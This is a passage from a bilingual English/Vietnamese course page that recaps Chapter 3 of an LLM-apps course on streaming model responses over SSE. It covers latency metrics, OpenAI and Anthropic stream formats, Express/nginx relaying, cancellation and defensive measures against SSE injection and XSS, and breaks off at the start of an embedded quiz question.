  <li>I can read <code>TTFT</code>, <code>ITL</code>, and <code>Spread% = (t_last − t_first) / Total × 100%</code> together to distinguish genuine progressive streaming (low <code>TTFT</code>, <strong>high</strong> <code>Spread%</code> — chunks spread steadily across most of the wait) from heavy prefill/thinking or a buffered &quot;fake stream&quot; dump (<code>TTFT ≈ Total</code>, very <strong>low</strong> <code>Spread%</code> such as 13%), and I know when NOT to stream (machine-read sync JSON, high-risk pre-moderated replies, and scheduled background jobs kept OFF by default).</li>
  <li>I know the exact wire differences between OpenAI Chat Completions streams (<code>stream_options: { include_usage: true }</code> producing a trailing <code>choices: []</code> usage chunk before <code>data: [DONE]</code>) and Anthropic Messages streams (<code>message_start</code> → <code>content_block_delta</code> → <code>message_delta</code> → <code>message_stop</code>, with <code>input_tokens</code> and <code>output_tokens</code> split across two events).</li>
  <li>I can write a raw <code>fetch</code> + <code>ReadableStream</code> SSE parser using stateful <code>TextDecoder(&#39;utf-8&#39;).decode(chunk, { stream: true })</code> and a frame buffer (normalizing <code>&#92;r&#92;n</code>, splitting on <code>&#92;n&#92;n</code>, skipping <code>: ping</code> comments) so split TCP packets never corrupt multi-byte UTF-8 characters or break JSON, and I use a <code>StreamAccumulator</code> so only <code>COMPLETED</code> streams get saved as final history.</li>
  <li>I relay LLM streams through a backend using <code>POST</code> + <code>fetch</code> + <code>ReadableStream</code> (never browser API keys, never <code>GET</code> <code>EventSource</code> that leaks prompts in URLs and auto-reconnects to re-bill), strip all four buffering bottlenecks (Express accumulation, gzip/brotli compression, nginx <code>proxy_buffering</code>, and CDN transforms), and verify with <code>curl -N</code>.</li>
  <li>I validate auth, input, and quota BEFORE flushing HTTP <code>200</code> SSE headers (and send a sanitized <code>event: error</code> once <code>res.headersSent</code> is <code>true</code>, instead of calling <code>res.status(429).json(...)</code> which hits <code>setHeader</code>/<code>writeHead</code> and throws <code>ERR_HTTP_HEADERS_SENT</code>), wrap every SSE payload in <code>JSON.stringify()</code> to block <strong>SSE frame injection</strong> (forging fake <code>event:</code>/<code>data:</code> lines via raw newlines — distinct from <strong>XSS</strong>, which executes HTML/JS in the browser if the UI uses raw <code>innerHTML</code>), and enforce a <code>drain</code> timeout on slow clients so backpressure never exhausts VPS RAM.</li>
  <li>I wire two-hop cancellation end-to-end — client <code>useRef</code> <code>AbortController</code> + <code>turnId</code> + <code>stopped</code> state without auto-retry, nginx keeping <code>proxy_ignore_client_abort off</code> (its default; zombies appear when someone flips it to <code>on</code>), Express <code>res.on(&#39;close&#39;)</code> + <code>!res.writableEnded</code> (avoiding the <code>req.on(&#39;close&#39;)</code> trap after <code>express.json()</code>), <code>AbortSignal.any()</code> handling both OpenAI&#39;s silent loop exit and Anthropic&#39;s <code>APIUserAbortError</code>, and <code>finally</code> accounting + cleanup that closes Cancel-to-Bypass-Quota loopholes.</li>
</ul>

<h3>Chapter 3 recap: five steps from blank-screen waits to an audited, cancellable SSE pipeline</h3>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">3.1 · UX &amp; Metrics</span><span class="lz-t">TTFT, Spread% &amp; 3 lanes</span><span class="lz-d">Turn 8-second blank screens (and 3x retry storms) into sub-second feedback, measure <code>TTFT</code>/<code>ITL</code>/<code>Spread%</code> to catch fake streams, and split AI tasks into SSE stream, sync JSON, or default-OFF background jobs.</span></div>
  <div class="lz-step"><span class="lz-k">3.2 · Stream API</span><span class="lz-t">Wire frames &amp; accumulator</span><span class="lz-d">Handle OpenAI <code>include_usage</code> + <code>[DONE]</code> and Anthropic named events, parse raw chunks with stateful <code>TextDecoder({ stream: true })</code>, and classify <code>COMPLETED</code> vs <code>TRUNCATED_MAX_TOKENS</code> vs <code>INCOMPLETE_STREAM</code>.</span></div>
  <div class="lz-step"><span class="lz-k">3.3 · SSE Relay</span><span class="lz-t">POST relay, zero buffer, safe wire</span><span class="lz-d">Normalize both SDKs behind <code>POST</code> + <code>fetch</code>, disable gzip and nginx <code>proxy_buffering</code>, separate pre- vs post-<code>headersSent</code> errors, send <code>: ping</code> heartbeats, wrap frames in <code>JSON.stringify()</code>, and cap slow-client backpressure.</span></div>
  <div class="lz-step"><span class="lz-k">3.4 · Cancellation</span><span class="lz-t">Two-hop abort &amp; quota lock</span><span class="lz-d">Use <code>useRef</code> + <code>turnId</code> on the client, <code>res.on(&#39;close&#39;)</code> + <code>!res.writableEnded</code> + <code>AbortSignal.any()</code> on Express, keep nginx <code>proxy_ignore_client_abort off</code>, and record usage + release slots inside <code>finally</code>.</span></div>
  <div class="lz-step"><span class="lz-k">3.5 · Lab &amp; M3</span><span class="lz-t">LabFlow SSE Gateway &amp; Audit</span><span class="lz-d">Unify all four layers into a verified Express 5 streaming gateway with concurrency guards, 7-byte &amp; 1-byte UTF-8 fuzz checks, <code>Spread%</code> audits, and zero zombie streams — ready for Chapter 4 structured outputs.</span></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — The three questions people miss most often.</strong> First, trusting <code>Content-Type: text/event-stream</code> or a low average <code>ITL</code> as proof of real streaming — recall <code>Spread% = (t_last − t_first) / Total × 100%</code>: a genuine stream has <strong>high</strong> <code>Spread%</code> (chunks arrive steadily across most of the wait), whereas a buffered proxy that dumps every chunk at the end shows tiny <code>ITL</code>, <code>TTFT ≈ Total</code>, and very <strong>low</strong> <code>Spread%</code> (such as 13%). Second, attaching upstream cancellation to <code>req.on(&#39;close&#39;)</code> on an Express <code>POST</code> route with <code>express.json()</code> (which fires immediately once the JSON body finishes parsing on healthy requests), or assuming OpenAI&#39;s <code>for await</code> throws an error on mid-stream abort (it exits silently, unlike Anthropic&#39;s <code>messages.stream()</code>). Third, confusing nginx <code>proxy_read_timeout</code> with a total stream duration cap — periodic <code>: ping</code> heartbeats keep bytes flowing regularly so proxies do not treat the stream as idle past their read threshold (exact Cloudflare HTTP 524 limits depend on the Cloudflare plan, observed around ~100–125 s on <code>cuongthai.com</code>) and continuously reset <code>proxy_read_timeout</code>, so only <code>AbortSignal.timeout()</code> enforces a hard total ceiling.</p></div>

<h3>Missed a question? Review map by lesson</h3>
<table>
  <thead>
    <tr><th>Question</th><th>Lesson to review</th><th>Core topic tested</th></tr>
  </thead>
  <tbody>
    <tr><td>Q1</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">3.1 — Why streaming matters</a></td><td><code>TTFT</code> / <code>ITL</code> / <code>Spread%</code> fake-stream detection and 3-lane AI routing</td></tr>
    <tr><td>Q2</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">3.2 — Stream API</a></td><td>OpenAI <code>include_usage</code> + <code>choices: []</code> vs Anthropic split <code>message_start</code>/<code>message_delta</code> usage</td></tr>
    <tr><td>Q3</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">3.2 — Stream API</a></td><td>Stateful <code>TextDecoder({ stream: true })</code> + <code>&#92;n&#92;n</code> frame buffer and <code>StreamAccumulator</code></td></tr>
    <tr><td>Q4</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">3.3 — SSE Web Relay</a></td><td><code>POST</code> + <code>fetch</code> vs <code>GET</code> <code>EventSource</code> and removing Express/gzip/nginx buffering</td></tr>
    <tr><td>Q5</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">3.3 — SSE Web Relay</a></td><td>Pre/post-<code>headersSent</code> errors, SSE injection vs XSS, and <code>res.write()</code> / <code>drain</code> backpressure</td></tr>
    <tr><td>Q6</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">3.4 — Stream Cancellation</a></td><td>Client <code>useRef</code> <code>AbortController</code>, <code>turnId</code> race guard, and clean <code>stopped</code> UX without auto-retry</td></tr>
    <tr><td>Q7</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">3.4 — Stream Cancellation</a></td><td>Express <code>res.on(&#39;close&#39;)</code> vs <code>req.on(&#39;close&#39;)</code>, OpenAI vs Anthropic abort behavior, nginx <code>proxy_ignore_client_abort</code></td></tr>
    <tr><td>Q8</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">3.4</a> &amp; <a href="/courses/llm-apps/learn?lessonSlug=llm-3-5-lab">3.5 Lab</a></td><td>Closing Cancel-to-Bypass-Quota in <code>finally</code> and boundaries of <code>: ping</code>, <code>proxy_read_timeout</code>, and <code>AbortSignal.timeout()</code></td></tr>
  </tbody>
</table>

<h3>What interviewers will ask</h3>
<div class="callout warn">
  <p><strong>1. Why do production AI chat apps use <code>POST</code> + <code>fetch</code> + <code>ReadableStream</code> instead of native <code>EventSource</code>?</strong><br>
  <code>EventSource</code> only supports <code>GET</code> (pushing prompts into query strings where they hit URL limits, leak into nginx/CDN access logs, and cannot carry custom <code>Authorization</code> headers) and automatically reconnects whenever a connection drops — silently re-submitting the prompt and billing the LLM twice. Relaying via a backend <code>POST</code> endpoint hides API keys, keeps prompts in the JSON body, normalizes OpenAI/Anthropic into one SSE contract, and gives the client full control over cancellation without unwanted retries.</p>
  <p><strong>2. How does cancelling a stream in Express differ from cancelling on the OpenAI vs Anthropic SDK?</strong><br>
  In Express behind <code>express.json()</code>, you must detect premature browser disconnects via <code>res.on(&#39;close&#39;)</code> paired with <code>!res.writableEnded</code> (never <code>req.on(&#39;close&#39;)</code>, which fires as soon as the POST body finishes reading on healthy requests), and keep nginx&#39;s <code>proxy_ignore_client_abort</code> at its default <code>off</code>. You then pass a combined <code>AbortSignal.any([clientAbort, hardTimeout, shutdown])</code> downstream. On mid-stream abort, <code>openai</code> v5&#39;s <code>for await</code> exits <em>silently</em> without throwing — so your code must check <code>signal.aborted</code> right after the loop — whereas <code>@anthropic-ai/sdk</code>&#39;s <code>messages.stream()</code> rejects with <code>APIUserAbortError</code> inside <code>catch</code>.</p>
  <p><strong>3. How is SSE injection different from XSS, and why is <code>JSON.stringify()</code> not enough on its own?</strong><br>
  <strong>SSE injection</strong> attacks the wire protocol: because SSE frames are separated by blank lines (<code>&#92;n&#92;n</code>), writing raw model text lets newlines forge fake <code>event: done</code> or <code>data:</code> frames — encoding every payload with <code>JSON.stringify({ text })</code> escapes newlines safely on the wire. <strong>XSS</strong> attacks the browser DOM after parsing: if the frontend renders that decoded string with raw <code>innerHTML</code>, malicious HTML/script tags still run, so the UI must use <code>textContent</code> or a sanitized markdown renderer (OWASP LLM05).</p>
</div>

<h3>Official docs to review if you miss a question</h3>
<a class="link-card" href="https://platform.openai.com/docs/api-reference/chat" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OpenAI API Reference — Chat Completions</span><span class="lc-sub">Review stream: true, stream_options.include_usage, choices[].delta, finish_reason, and trailing usage frames before [DONE].</span></span>
</a>
<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Anthropic Docs — Messages API</span><span class="lc-sub">Review SSE event lifecycle (message_start, content_block_delta, message_delta, message_stop, ping) and split input/output usage reporting.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN — Server-sent events</span><span class="lc-sub">Review text/event-stream framing, comment keepalives, EventSource GET/auto-reconnect behavior, and HTTP/1.1 vs HTTP/2 connection limits.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/AbortController" target="_blank" rel="noopener">
  <span class="lc-ico">🛑</span>
  <span class="lc-body"><span class="lc-title">MDN — AbortController &amp; AbortSignal</span><span class="lc-sub">Review controller.abort(), AbortSignal.any(), AbortSignal.timeout(), and propagating cancellation through fetch and ReadableStream.</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Reference checklist for Improper Output Handling (LLM05) and Unbounded Consumption / Denial of Wallet (LLM10) on streaming endpoints.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 3 · Bài 3.6 · Kiểm tra</span>
<h2>Kiểm tra những gì đọng lại từ Chương 3 trước khi sang Chương 4</h2>
<p class="lead">Tám câu hỏi tình huống streaming, chuyển tiếp SSE và huỷ luồng thực chiến phủ trọn toàn bộ Chương 3 — bộ chỉ số trải nghiệm (<code>TTFT</code>, <code>ITL</code>, <code>Spread%</code>) và định tuyến AI 3 làn, định dạng dây mạng cùng khung <code>usage</code> trên OpenAI vs Anthropic, bộ phân tích (parser) SSE giữ nguyên UTF-8 tiếng Việt và máy trạng thái <code>StreamAccumulator</code>, chuyển tiếp Express + nginx không đệm bằng <code>POST</code> + <code>fetch</code>, lỗi trước/sau <code>headersSent</code> kèm tách bạch tiêm khung SSE với XSS và áp suất ngược (backpressure), <code>AbortController</code> + <code>turnId</code> phía client, bẫy <code>req.on(&#39;close&#39;)</code> + <code>AbortSignal.any()</code> phía Express, và khoá lỗ hổng huỷ để trốn hạn mức từ Lab 3. Thời gian làm bài là 12 phút; hãy trả lời bằng trí nhớ trước khi lật lại bài cũ.</p>

<div class="callout ok"><p><strong>Mục tiêu: đạt 7/8 câu.</strong> Các câu hỏi đi đúng thứ tự bài trong Chương 3 (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Bài 3.1</a> → <a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Bài 3.2</a> → <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a> → <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4</a> → <a href="/courses/llm-apps/learn?lessonSlug=llm-3-5-lab">Lab 3.5</a>). Khi đạt từ 7/8 trở lên, bạn đã sẵn sàng bước tiếp sang <a href="/courses/llm-apps/learn?lessonSlug=llm-4-1-vi-sao-structured">Bài 4.1 — Vì sao output văn bản tự do làm vỡ code</a>.</p></div>

<h3>Tự kiểm trước khi làm</h3>
<ul>
  <li>Tôi đọc kết hợp được <code>TTFT</code>, <code>ITL</code> và <code>Spread% = (t_last − t_first) / Total × 100%</code> để phân biệt luồng chảy mượt thật (<code>TTFT</code> thấp, <code>Spread%</code> <strong>cao</strong> — các chunk trải đều qua phần lớn thời gian chờ) với pha tiền xử lý (prefill)/suy luận nặng hay &quot;stream giả&quot; bị gom đệm (<code>TTFT ≈ Total</code>, <code>Spread%</code> rất <strong>thấp</strong> như 13%), và biết rõ khi nào KHÔNG nên stream (JSON đồng bộ cho máy đọc, nội dung rủi ro cao cần kiểm duyệt trước, và tác vụ chạy nền luôn giữ mặc định TẮT).</li>
  <li>Tôi nắm chắc khác biệt trên dây mạng giữa stream của OpenAI Chat Completions (<code>stream_options: { include_usage: true }</code> sinh thêm khung <code>choices: []</code> chứa <code>usage</code> ngay trước <code>data: [DONE]</code>) và Anthropic Messages (<code>message_start</code> → <code>content_block_delta</code> → <code>message_delta</code> → <code>message_stop</code>, với <code>input_tokens</code> và <code>output_tokens</code> tách ở hai sự kiện khác nhau).</li>
  <li>Tôi viết được bộ phân tích (parser) SSE thô trên <code>fetch</code> + <code>ReadableStream</code> dùng <code>TextDecoder(&#39;utf-8&#39;).decode(chunk, { stream: true })</code> có trạng thái cùng bộ đệm khung (chuẩn hoá <code>&#92;r&#92;n</code>, tách theo <code>&#92;n&#92;n</code>, bỏ qua dòng chú thích <code>: ping</code>) để gói TCP bị cắt lẻ không làm hỏng ký tự UTF-8 nhiều byte hay vỡ JSON, và dùng <code>StreamAccumulator</code> để chỉ lưu lịch sử chính thức khi trạng thái là <code>COMPLETED</code>.</li>
  <li>Tôi chuyển tiếp stream LLM qua backend bằng <code>POST</code> + <code>fetch</code> + <code>ReadableStream</code> (không bao giờ để API key trên trình duyệt, không dùng <code>GET</code> <code>EventSource</code> làm lộ prompt trên URL và tự nối lại gây tính tiền kép), gỡ sạch 4 cổ chai gom đệm (code Express tự gom, nén gzip/brotli, <code>proxy_buffering</code> của nginx và biến đổi của CDN) và kiểm chứng bằng <code>curl -N</code>.</li>
  <li>Tôi kiểm tra xác thực, đầu vào và hạn mức TRƯỚC khi xả header SSE HTTP <code>200</code> (và phát <code>event: error</code> đã lọc sạch một khi <code>res.headersSent</code> đã là <code>true</code>, thay vì gọi <code>res.status(429).json(...)</code> vốn chạm <code>setHeader</code>/<code>writeHead</code> và ném <code>ERR_HTTP_HEADERS_SENT</code>), bọc mọi payload SSE bằng <code>JSON.stringify()</code> để chặn <strong>tiêm khung SSE (SSE injection)</strong> (chèn xuống dòng thô giả mạo dòng <code>event:</code>/<code>data:</code> — khác với <strong>XSS</strong> vốn chạy HTML/JS trên trình duyệt nếu UI dùng <code>innerHTML</code> thô), và đặt hẹn giờ chờ <code>drain</code> với client đọc chậm để áp suất ngược không làm tràn RAM VPS.</li>
  <li>Tôi nối được chuỗi huỷ hai chặng xuyên suốt — phía client dùng <code>AbortController</code> trong <code>useRef</code> + <code>turnId</code> + trạng thái <code>stopped</code> không tự retry, nginx giữ nguyên <code>proxy_ignore_client_abort off</code> (mặc định là <code>off</code>; zombie chỉ sinh ra khi có ai đó bật <code>on</code>), Express lắng nghe <code>res.on(&#39;close&#39;)</code> + <code>!res.writableEnded</code> (tránh bẫy <code>req.on(&#39;close&#39;)</code> sau <code>express.json()</code>), gộp tín hiệu bằng <code>AbortSignal.any()</code> xử lý đúng cả thoát êm của OpenAI lẫn <code>APIUserAbortError</code> của Anthropic, và luôn hạch toán + dọn tài nguyên trong <code>finally</code> để khoá lỗ hổng huỷ trốn hạn mức.</li>
</ul>

<h3>Ôn nhanh mạch Chương 3: năm bước từ màn hình trắng chờ đợi tới đường ống SSE có kiểm toán và huỷ xuyên suốt</h3>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">3.1 · UX &amp; Chỉ số</span><span class="lz-t">TTFT, Spread% &amp; 3 làn</span><span class="lz-d">Biến 8 giây màn hình trắng (và bão bấm gửi lại tốn gấp 3x token) thành phản hồi dưới 1 giây, đo <code>TTFT</code>/<code>ITL</code>/<code>Spread%</code> để bắt stream giả, và tách việc AI thành 3 làn: stream SSE, JSON đồng bộ, việc chạy nền mặc định TẮT.</span></div>
  <div class="lz-step"><span class="lz-k">3.2 · Stream API</span><span class="lz-t">Khung dây mạng &amp; bộ ghép</span><span class="lz-d">Xử lý đúng <code>include_usage</code> + <code>[DONE]</code> của OpenAI và chuỗi sự kiện đặt tên của Anthropic, parse gói thô bằng <code>TextDecoder({ stream: true })</code> có trạng thái, và phân loại <code>COMPLETED</code> vs <code>TRUNCATED_MAX_TOKENS</code> vs <code>INCOMPLETE_STREAM</code>.</span></div>
  <div class="lz-step"><span class="lz-k">3.3 · Relay SSE</span><span class="lz-t">POST relay, không đệm, an toàn</span><span class="lz-d">Chuẩn hoá hai SDK sau <code>POST</code> + <code>fetch</code>, tắt gzip và <code>proxy_buffering</code> của nginx, tách lỗi trước/sau <code>headersSent</code>, gửi nhịp tim <code>: ping</code>, bọc khung bằng <code>JSON.stringify()</code> và chặn tràn RAM do client đọc chậm.</span></div>
  <div class="lz-step"><span class="lz-k">3.4 · Huỷ Stream</span><span class="lz-t">Huỷ hai chặng &amp; chốt hạn mức</span><span class="lz-d">Dùng <code>useRef</code> + <code>turnId</code> ở client, <code>res.on(&#39;close&#39;)</code> + <code>!res.writableEnded</code> + <code>AbortSignal.any()</code> ở Express, giữ nginx <code>proxy_ignore_client_abort off</code>, và cộng sổ hạn mức + nhả slot ngay trong <code>finally</code>.</span></div>
  <div class="lz-step"><span class="lz-k">3.5 · Lab &amp; Mốc 3</span><span class="lz-t">Cổng SSE &amp; Kiểm toán LabFlow</span><span class="lz-d">Hợp nhất cả bốn lớp thành cổng streaming Express 5 đã kiểm chứng với chốt đồng thời, kiểm thử cắt gói UTF-8 7 byte &amp; 1 byte, kiểm toán <code>Spread%</code> và 0 zombie stream — sẵn sàng sang Chương 4 về output có cấu trúc.</span></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Ba câu người mới hay chọn nhầm nhất.</strong> Thứ nhất, tin vào header <code>Content-Type: text/event-stream</code> hoặc thấy <code>ITL</code> trung bình rất nhỏ đã tưởng là stream mượt thật — nhớ công thức <code>Spread% = (t_last − t_first) / Total × 100%</code>: stream thật có <code>Spread%</code> <strong>cao</strong> (các chunk trải đều phần lớn thời gian chờ), còn một proxy gom đệm xả toàn bộ mẩu ở cuối cho <code>ITL</code> siêu nhỏ, <code>TTFT ≈ Total</code> và <code>Spread%</code> rất <strong>thấp</strong> (như 13%). Thứ hai, gắn huỷ upstream vào <code>req.on(&#39;close&#39;)</code> trên route <code>POST</code> Express có <code>express.json()</code> (sự kiện này nổ ngay khi đọc xong body JSON trên chính request khoẻ mạnh), hoặc tưởng vòng <code>for await</code> của OpenAI sẽ ném lỗi khi huỷ giữa stream (thực tế nó thoát êm, khác với <code>messages.stream()</code> của Anthropic). Thứ ba, nhầm <code>proxy_read_timeout</code> của nginx với trần tổng thời lượng stream — nhịp tim <code>: ping</code> định kỳ giúp luồng có byte chảy đều nên tránh bị proxy coi là im lặng quá ngưỡng (ngưỡng cắt HTTP 524 chính xác phụ thuộc gói Cloudflare, trên <code>cuongthai.com</code> ghi nhận khoảng ~100–125 giây) đồng thời liên tục đặt lại <code>proxy_read_timeout</code>, nên chỉ <code>AbortSignal.timeout()</code> mới khống chế tổng thời lượng cứng.</p></div>

<h3>Làm sai câu nào ⇒ ôn lại bài nào</h3>
<table>
  <thead>
    <tr><th>Câu hỏi</th><th>Bài cần ôn lại</th><th>Trọng tâm kiến thức</th></tr>
  </thead>
  <tbody>
    <tr><td>Câu 1</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Bài 3.1 — Vì sao streaming quan trọng</a></td><td>Bộ chỉ số <code>TTFT</code> / <code>ITL</code> / <code>Spread%</code> bắt stream giả và định tuyến AI 3 làn</td></tr>
    <tr><td>Câu 2</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Bài 3.2 — Stream API</a></td><td>OpenAI <code>include_usage</code> + <code>choices: []</code> vs Anthropic tách usage ở <code>message_start</code>/<code>message_delta</code></td></tr>
    <tr><td>Câu 3</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Bài 3.2 — Stream API</a></td><td><code>TextDecoder({ stream: true })</code> có trạng thái + bộ đệm khung <code>&#92;n&#92;n</code> và <code>StreamAccumulator</code></td></tr>
    <tr><td>Câu 4</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3 — Chuyển tiếp SSE</a></td><td><code>POST</code> + <code>fetch</code> thay cho <code>GET</code> <code>EventSource</code> và gỡ cổ chai đệm Express/gzip/nginx</td></tr>
    <tr><td>Câu 5</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3 — Chuyển tiếp SSE</a></td><td>Lỗi trước/sau <code>headersSent</code>, phân biệt SSE injection vs XSS và áp suất ngược <code>res.write()</code> / <code>drain</code></td></tr>
    <tr><td>Câu 6</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4 — Huỷ stream</a></td><td><code>AbortController</code> trong <code>useRef</code> phía client, chốt <code>turnId</code> và trạng thái <code>stopped</code> không auto-retry</td></tr>
    <tr><td>Câu 7</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4 — Huỷ stream</a></td><td><code>res.on(&#39;close&#39;)</code> vs <code>req.on(&#39;close&#39;)</code> trên Express, hành vi huỷ OpenAI vs Anthropic, nginx <code>proxy_ignore_client_abort</code></td></tr>
    <tr><td>Câu 8</td><td><a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4</a> &amp; <a href="/courses/llm-apps/learn?lessonSlug=llm-3-5-lab">Lab 3.5</a></td><td>Khoá lỗ hổng huỷ trốn hạn mức trong <code>finally</code> và ranh giới giữa <code>: ping</code>, <code>proxy_read_timeout</code>, <code>AbortSignal.timeout()</code></td></tr>
  </tbody>
</table>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<div class="callout warn">
  <p><strong>1. Vì sao ứng dụng chat AI dùng <code>POST</code> + <code>fetch</code> + <code>ReadableStream</code> thay vì <code>EventSource</code> có sẵn?</strong><br>
  <code>EventSource</code> chỉ hỗ trợ <code>GET</code> (đẩy prompt lên query string dễ đụng giới hạn độ dài URL, lộ sạch trong access log của nginx/CDN và không gắn được header <code>Authorization</code>) đồng thời tự động nối lại mỗi khi mạng chập — âm thầm gửi lại prompt và làm tính tiền LLM hai lần. Chuyển tiếp qua endpoint <code>POST</code> ở backend giúp giấu kín API key, gửi prompt an toàn trong body JSON, chuẩn hoá OpenAI/Anthropic về một hợp đồng SSE thống nhất và cho phía client chủ động huỷ mà không bị retry ngoài ý muốn.</p>
  <p><strong>2. Huỷ stream ở Express khác với huỷ ở SDK OpenAI và Anthropic thế nào?</strong><br>
  Trên Express có <code>express.json()</code>, phải bắt tín hiệu trình duyệt ngắt kết nối sớm bằng <code>res.on(&#39;close&#39;)</code> kết hợp <code>!res.writableEnded</code> (tuyệt đối không dùng <code>req.on(&#39;close&#39;)</code> vì nó nổ ngay khi đọc xong body POST trên request khoẻ), đồng thời giữ nguyên mặc định <code>proxy_ignore_client_abort off</code> ở nginx. Sau đó truyền tín hiệu gộp <code>AbortSignal.any([clientAbort, hardTimeout, shutdown])</code> xuống SDK. Khi bị huỷ giữa luồng, vòng <code>for await</code> của <code>openai</code> v5 thoát <em>êm</em> không ném ngoại lệ — nên code bắt buộc kiểm <code>signal.aborted</code> ngay sau vòng lặp — trong khi <code>messages.stream()</code> của <code>@anthropic-ai/sdk</code> ném <code>APIUserAbortError</code> nhảy vào nhánh <code>catch</code>.</p>
  <p><strong>3. Tiêm khung SSE (SSE injection) khác XSS ở chỗ nào, và vì sao chỉ bọc <code>JSON.stringify()</code> là chưa đủ?</strong><br>
  <strong>SSE injection</strong> tấn công ở tầng giao thức dây mạng: vì các khung SSE phân tách bằng dòng trống (<code>&#92;n&#92;n</code>), nối thẳng chữ thô của model cho phép ký tự xuống dòng giả mạo khung <code>event: done</code> hoặc <code>data:</code> — bọc payload bằng <code>JSON.stringify({ text })</code> thoát ký tự xuống dòng an toàn trên dây mạng. <strong>XSS</strong> lại tấn công ở DOM trình duyệt sau khi giải mã xong: nếu frontend đổ chuỗi đó vào <code>innerHTML</code> thô, thẻ HTML/script độc hại vẫn chạy, nên phía giao diện vẫn phải dùng <code>textContent</code> hoặc bộ render markdown đã lọc sạch (OWASP LLM05).</p>
</div>

<h3>Tài liệu chính thức để tra lại khi làm sai</h3>
<a class="link-card" href="https://platform.openai.com/docs/api-reference/chat" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OpenAI API Reference — Chat Completions</span><span class="lc-sub">Tra lại stream: true, stream_options.include_usage, choices[].delta, finish_reason và khung usage đứng trước [DONE].</span></span>
</a>
<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Anthropic Docs — Messages API</span><span class="lc-sub">Tra lại vòng đời sự kiện SSE (message_start, content_block_delta, message_delta, message_stop, ping) và cách tách usage đầu vào/đầu ra.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN — Server-sent events</span><span class="lc-sub">Tra lại định dạng khung text/event-stream, dòng chú thích giữ kết nối, hành vi GET/tự nối lại của EventSource và giới hạn kết nối HTTP/1.1 vs HTTP/2.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/AbortController" target="_blank" rel="noopener">
  <span class="lc-ico">🛑</span>
  <span class="lc-body"><span class="lc-title">MDN — AbortController &amp; AbortSignal</span><span class="lc-sub">Tra lại controller.abort(), AbortSignal.any(), AbortSignal.timeout() và cách truyền tín hiệu huỷ qua fetch cùng ReadableStream.</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Danh mục tham chiếu về xử lý output không an toàn (LLM05) và tiêu thụ tài nguyên không giới hạn / Denial of Wallet (LLM10) trên endpoint streaming.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "In LabFlow's staging test, you benchmark Gateway X on a streaming chat reply and observe: HTTP 200, Content-Type: text/event-stream, TTFT = 532 ms, Total = 609 ms, ITL avg = 1.7 ms, Spread% = (t_last - t_first) / Total * 100% = 13% (chunks burst out together at the end). Meanwhile, a teammate proposes turning on SSE streaming for EVERY AI route — including the machine-read JSON ticket classifier and the scheduled morning digest job (currently default OFF). What do the Gateway X metrics prove, and how should LabFlow route these features?|||Trong bản thử staging của LabFlow, bạn đo Cổng X trên một câu chat streaming và thấy: HTTP 200, Content-Type: text/event-stream, TTFT = 532 ms, Total = 609 ms, ITL avg = 1.7 ms, Spread% = (t_last - t_first) / Total * 100% = 13% (các chunk đổ ập ra cùng lúc ở cuối). Cùng lúc đó, một bạn đề xuất bật SSE streaming cho MỌI route AI — kể cả bộ phân loại ticket trả JSON cho máy đọc và job bản tin tự động mỗi sáng (đang mặc định 